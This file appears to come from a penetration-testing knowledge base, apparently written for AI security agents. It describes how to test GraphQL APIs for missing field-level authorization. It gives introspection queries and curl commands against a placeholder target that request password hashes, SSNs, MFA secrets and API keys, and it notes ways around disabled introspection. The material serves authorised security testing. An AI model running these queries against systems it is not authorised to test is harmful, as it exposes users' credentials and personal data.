# GraphQL Over-Fetch Queries

GraphQL lets the client choose the fields, so every field on a type is reachable unless
field-level authorization exists. Read `knowledge-base/protocols/graphql/README.md` for the
transport mechanics; this file is the information-disclosure-specific query set.

## 1. Enumerate the fields of a sensitive type

```json
{
  "query": "{ __type(name: \"User\") { fields { name type { name kind } } } }"
}
```

```bash
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"query":"{ __type(name: \"User\") { fields { name type { name kind } } } }"}' | jq .
```

Cross-reference every returned field name against
`wordlists/sensitive_response_fields.txt` — the intersection is the target list for step 2.

Repeat for the other object types that carry data (`Order`, `Account`, `Transaction`, `Member`,
`Payment`, …), not just `User`.

## 2. Attempt to select the sensitive fields

```graphql
query {
  users {
    id
    email
    passwordHash
    socialSecurityNumber
    internalNotes
    lastLoginIp
    mfaSecret
    apiKey
  }
}
```

```bash
curl --max-time 30 --connect-timeout 10 -sk -X POST "https://target.com/graphql" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -d '{"query":"query { users { id email passwordHash socialSecurityNumber internalNotes lastLoginIp mfaSecret apiKey } }"}' | jq .
```

**A `200` with data and no `errors` array is direct proof there is no field-level
authorization.** Field names are schema-specific — build the selection set from what step 1
actually returned rather than sending this list blind.

## 3. If introspection is disabled

Introspection being off is not a fix, only an obstacle. Recover field names from:
- The frontend JS bundle — GraphQL documents are usually embedded in the client
- Source maps, if deployed (see the README's source-map section)
- Error messages on a wrong field name, which often suggest the correct one ("Did you mean …?")

## Reporting

The proof is the response body containing the sensitive fields, plus the introspection output
showing they exist on the type. Note explicitly whether the same query works for **other users'**
objects — that crosses into BOLA/IDOR territory and belongs with `idor-agent`.
